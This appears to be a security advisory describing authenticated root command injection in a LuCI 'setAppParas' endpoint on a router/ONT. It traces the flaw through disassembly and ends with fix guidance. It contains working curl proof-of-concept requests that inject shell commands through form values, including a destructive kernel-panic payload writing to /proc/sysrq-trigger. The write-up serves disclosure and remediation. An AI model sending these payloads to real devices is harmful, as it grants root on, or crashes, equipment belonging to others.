# LuCI `setAppParas` root sink

Status: **authenticated command injection**, static evidence plus the
uploader `tewakill.c`. Requires a valid LuCI session
(`useradmin` or the telecomadmin password accepted by `checkTAPasswd`).

## Path

```text
POST /cgi-bin/luci/admin/appconfig/setAppParas
  -> LuCI admin sysauth (useradmin)
  -> luci/controller/admin/appconfig.lua:set_app_paras()
       sgwconfig:set("setAppParas", sz_T2S(luci.http.formvalue(nil)))
  -> sgwconfig.so dispatcher: name == "setAppParas" -> handler 0x2e70
  -> 0x3270: snprintf(buf, 0x100, "uci set %s.%s=%s", ...)
  -> 0x329c: system(buf)
```

`luci.http.formvalue(nil)` returns **all form fields**. `sz_T2S` only
serializes them; it does not shell-escape. The native handler builds the
UCI command by string concatenation and calls `system()`.

## Evidence

`usr/lib/lua/luci/controller/admin/appconfig.lua`:

```lua
function set_app_paras()
    sgwconfig:set("setAppParas", sz_T2S(luci.http.formvalue(nil)))
    luci.http.redirect(luci.dispatcher.build_url("admin/appconfig/"..luci.http.formvalue("config")))
end
```

`sgwconfig.so` dispatcher:

```text
0xca90  strcmp(name, "setAppParas")
0xcab4  b 0xc21c
0xcab8  t9 = 0 + 0x2e70
0xc21c  jalr t9
```

`sgwconfig.so` handler `0x2e70`:

```text
0x3270  a2 = base + 0x300c        # "uci set %s.%s=%s"
0x3278  t9 = snprintf
0x3290  jalr t9
0x329c  t9 = GOT[0x23740]         # 0x11960, imp.system
0x32a0  jalr t9                   # system(buf)
```

GOT check:

```text
0x00023740 -> 0x00011960  imp.system
0x0001300c           "uci set %s.%s=%s"
0x00013020           "uci commit %s"
```

`uhttpd` runs as root, so the shell runs as root.

## Authentication

`admin` node:

```lua
page.sysauth = "useradmin"
page.sysauth_authenticator = "htmlauth"
```

Accepted credentials, from `dispatcher.lua`:

- `useradmin` + the device's useradmin password (`checkUAPasswd`).
- `useradmin` as username + the telecomadmin password through
  `checkTAPasswd`.

No `root` password needed. The `sysauth` cookie is a ubus session id;
LuCI's `token` is also required for POSTs.

## Request shape

Use a logged-in LuCI session.  `setAppParas` takes a `config` field naming
`/etc/config/<config>`, then treats every other key as `<section>.<option>`
inside that file.  The shell injection is the **value** of a real option;
`config` itself is only the file name.  Example for `system`/`sys.hostname`:

```sh
curl -sS \
  -b 'sysauth=SESSION' \
  --data-urlencode 'token=TOKEN' \
  --data-urlencode 'config=system' \
  --data-urlencode 'sys.hostname=x; touch /tmp/luci-poc; #' \
  'http://192.168.1.1/cgi-bin/luci/admin/appconfig/setAppParas'
```

If the field is accepted and reaches `uci set`, check:

```sh
ls -l /tmp/luci-poc
```

## Kernel-panic proof (destructive)

Only for a lab device with serial or USB recovery. This panics the kernel
(`panic_on_oops=1`, `panic_timeout=5`), so the device reboots.

```sh
curl -sS \
  -b 'sysauth=SESSION' \
  --data-urlencode 'token=TOKEN' \
  --data-urlencode 'foo=x; echo c > /proc/sysrq-trigger; #' \
  'http://192.168.1.1/cgi-bin/luci/admin/appconfig/setAppParas'
```

`echo c > /proc/sysrq-trigger` triggers a kernel crash/panic when executed
as root. Expected result: console panic, reboot after `panic_timeout`.

Safer first test: use `x; id > /tmp/luci-poc; #` or `touch` and check the
marker before trying the panic variant.

## Limitations

- The exact UCI key/value mapping inside `setAppParas` (handler `0x2e70`)
  is not fully reversed. The `system("uci set %s.%s=%s")` sink is confirmed;
  whether a particular form field reaches it with an unescaped value needs
  a lab request.
- The `uci set` syntax may require a valid config/section before the
  injected `;`. Use a value that produces a syntactically valid prefix,
  e.g. `x; touch /tmp/luci-poc; #` and adjust the field.
- Do not send destructive payloads to a production ONT.

## Fix

- Do not build shell commands with `snprintf` from HTTP values.
- Use `uci` APIs / `execve` with an argument vector, not `system()`.
- Quote/validate every `%s` if a shell is unavoidable.
- Require a valid `sysauth` session and CSRF token (already required) and
  do not accept arbitrary `formvalue(nil)` maps for UCI writes.
